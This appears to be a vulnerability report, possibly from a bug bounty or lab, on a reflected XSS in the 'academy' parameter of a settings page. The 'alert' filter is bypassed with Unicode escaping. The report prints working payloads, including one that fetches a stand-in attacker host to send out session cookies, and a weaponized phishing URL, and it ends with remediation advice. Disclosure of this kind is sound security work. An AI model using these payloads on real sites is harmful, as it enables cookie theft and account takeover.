## Title
Unauthenticated Reflected XSS in `academy` Parameter Bypasses Function Filter via Unicode Escaping Allows Arbitrary JavaScript Execution

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
An unauthenticated Reflected Cross-Site Scripting (`XSS`) vulnerability exists in the settings page at `https://settings.pwnedbox.site/`. The `academy` parameter reflects user input into the HTTP response without context-aware output encoding. The filter blocks the literal `alert()` function, but it is bypassable using Unicode escaping `(\u0061lert(1))`, executing arbitrary JavaScript in a victim's browser.


## Vulnerable Endpoint
`https://settings.pwnedbox.site/`

## Payload Used
```
  cybrnoob'"<><iMg src=x onerror=\u0061lert(1)>
  cybrnoob'"<><iMg src=x onerror=\u0066etch('https://attacker.tld/steal?c='+document.cookie)>
```
## POC / Steps to Reproduce
1. Initial recon helped disover the following parameters as seen in the screenshot below.
  <img width="1504" height="162" alt="Screenshot 2026-11-29 at 9 31 37 PM" src="https://github.com/user-attachments/assets/aede3596-cd4e-458a-8c08-1e4d753879ab" />

2. It was found the `academy` parameter reflects its value in the source code.
    <img width="549" height="256" alt="Screenshot 2026-11-29 at 9 33 46 PM" src="https://github.com/user-attachments/assets/a3b40ef4-36e7-4865-93e4-6e4cc88aeca6" />

3. Injecting the payload shows that it is reflected in the source code.
   - Here it can be seen that the function `alert()` is being filtered out.
    <img width="960" height="540" alt="SCR-20261129-sseg" src="https://github.com/user-attachments/assets/091de5e5-192a-461a-b51c-235f28a3780f" />

4. Attempt to inject the same payload `alert(1)` by URL Encoding `\u0061lert(1)`
    <img width="960" height="540" alt="SCR-20261129-stcw" src="https://github.com/user-attachments/assets/774a589a-3c6a-468e-aca9-b9bd3207c199" />
    <img width="960" height="540" alt="SCR-20261129-stga" src="https://github.com/user-attachments/assets/6797cf36-f513-4c9a-a552-a5080f647d1c" />

5. Craft a weaponized URL (e.g., `https://settings.pwnedbox.site/?academy=<iMg src=x onerror=\u0066etch('https://attacker.tld/steal?c='+document.cookie)>`) and deliver it to a victim via phishing, malicious link, or social engineering; upon opening the link, the payload executes in the victim's browser origin without any user interaction beyond clicking the link.

## Impact / Risk
1. An attacker can steal session cookies and impersonate the victim.
2. Malicious script can display fake login forms and steal credentials.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat the `academy` parameter and all other settings parameters as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
